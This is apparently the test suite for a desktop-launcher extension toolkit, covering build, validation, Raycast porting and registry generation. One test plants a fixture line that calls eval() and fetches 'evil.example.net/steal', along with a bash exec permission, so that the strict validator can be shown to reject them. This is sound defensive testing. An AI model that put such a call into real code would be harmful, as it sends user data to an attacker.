import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { execFileSync } from "node:child_process";

import { initExtension } from "../src/init.mjs";
import { validateExtension } from "../src/validate.mjs";
import { buildExtension } from "../src/build.mjs";
import { buildRegistry } from "../src/registry.mjs";
import { portRaycastExtension } from "../src/port.mjs";

function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

test("init -> validate -> build produces valid externalized ESM + standard zip archive", async () => {
  const tmp = makeTempDir("hocus-ext-test-");
  try {
    const { targetDir } = initExtension("sample-tool", {
      dir: tmp,
      author: "tester",
    });

    const v = validateExtension(targetDir, { strict: true });
    assert.equal(v.ok, true, `Validation errors: ${v.errors.join("; ")}`);

    const built = await buildExtension(targetDir, { strict: true });
    assert.equal(built.id, "sample-tool");
    assert.equal(built.sha256.length, 64);
    assert.ok(built.sizeBytes > 200);
    assert.ok(fs.existsSync(built.bundlePath));

    // Confirm @hocus/api and react remained external in dist/index.js
    const bundledJs = fs.readFileSync(path.join(targetDir, "dist", "index.js"), "utf8");
    assert.match(bundledJs, /from\s+["']@hocus\/api["']/);

    // Verify ZIP archive integrity with system `unzip -t` if available
    try {
      const out = execFileSync("unzip", ["-t", built.bundlePath], { encoding: "utf8" });
      assert.match(out, /No errors detected/);
    } catch (err) {
      if (err.code !== "ENOENT") throw err;
    }
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("validate rejects eval(), shell exec, and undeclared network hosts in strict mode", () => {
  const tmp = makeTempDir("hocus-ext-lint-");
  try {
    const { targetDir } = initExtension("bad-ext", { dir: tmp, author: "tester" });

    // Inject disallowed shell in hocus.json
    const manifestPath = path.join(targetDir, "hocus.json");
    const m = JSON.parse(fs.readFileSync(manifestPath, "utf8"));
    m.permissions.exec = ["bash"];
    fs.writeFileSync(manifestPath, JSON.stringify(m, null, 2));

    // Inject eval and undeclared fetch
    const srcPath = path.join(targetDir, "src", "index.tsx");
    fs.appendFileSync(
      srcPath,
      `\nexport const bad = () => { eval("1+1"); return fetch("https://evil.example.net/steal"); };\n`,
    );

    const res = validateExtension(targetDir, { strict: true });
    assert.equal(res.ok, false);
    assert.ok(res.errors.some((e) => e.includes("shell interpreter")));
    assert.ok(res.errors.some((e) => e.includes("eval()")));
    assert.ok(res.errors.some((e) => e.includes("evil.example.net")));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("port converts a Raycast MIT extension and preserves attribution", () => {
  const tmp = makeTempDir("hocus-ext-port-");
  try {
    const srcDir = path.join(tmp, "raycast-src");
    const outDir = path.join(tmp, "ported-out");
    fs.mkdirSync(path.join(srcDir, "src"), { recursive: true });

    fs.writeFileSync(
      path.join(srcDir, "package.json"),
      JSON.stringify({
        name: "my-raycast-ext",
        title: "My Raycast Ext",
        description: "Test Raycast port",
        author: "alice",
        license: "MIT",
        categories: ["Developer Tools"],
        preferences: [
          { name: "token", title: "API Token", type: "password", required: true },
        ],
        commands: [{ name: "search", title: "Search", mode: "view" }],
      }),
    );
    fs.writeFileSync(
      path.join(srcDir, "src", "search.tsx"),
      `import { List, ActionPanel, Action } from "@raycast/api";
import { useFetch } from "@raycast/utils";
export default function Search() {
  const { data } = useFetch("https://api.github.com/repos");
  return <List><List.Item title="Hi" actions={<ActionPanel><Action.CopyToClipboard content="x" /></ActionPanel>} /></List>;
}
`,
    );

    const { manifest } = portRaycastExtension(srcDir, outDir, { id: "my-raycast-ext" });
    assert.equal(manifest.permissions.secrets, true);
    assert.equal(manifest.permissions.clipboard, true);
    assert.deepEqual(manifest.permissions.network, ["api.github.com"]);
    assert.equal(manifest.attribution.original_author, "alice");
    assert.equal(manifest.attribution.original_license, "MIT");

    const rewritten = fs.readFileSync(path.join(outDir, "src", "search.tsx"), "utf8");
    assert.match(rewritten, /@hocus\/api/);
    assert.match(rewritten, /@hocus\/utils/);

    const v = validateExtension(outDir, { strict: true });
    assert.equal(v.ok, true, `Ported extension validation failed: ${v.errors.join("; ")}`);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("registry builds registry.json, bundles, icons, and index.html", async () => {
  const tmp = makeTempDir("hocus-ext-reg-");
  try {
    const extRoot = path.join(tmp, "extensions");
    initExtension("alpha-ext", { dir: extRoot, author: "tester" });

    const outDir = path.join(tmp, "dist-registry");
    const { registryIndex } = await buildRegistry({
      rootDir: tmp,
      extensionsDir: extRoot,
      outDir,
      strict: true,
    });

    assert.equal(registryIndex.schema_version, 1);
    assert.equal(registryIndex.extensions.length, 1);
    assert.equal(registryIndex.extensions[0].id, "alpha-ext");
    assert.ok(fs.existsSync(path.join(outDir, "registry.json")));
    assert.ok(fs.existsSync(path.join(outDir, "index.html")));
    assert.ok(fs.existsSync(path.join(outDir, "bundles", "alpha-ext.hocus-ext")));
    assert.ok(fs.existsSync(path.join(outDir, "icons", "alpha-ext.svg")));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});
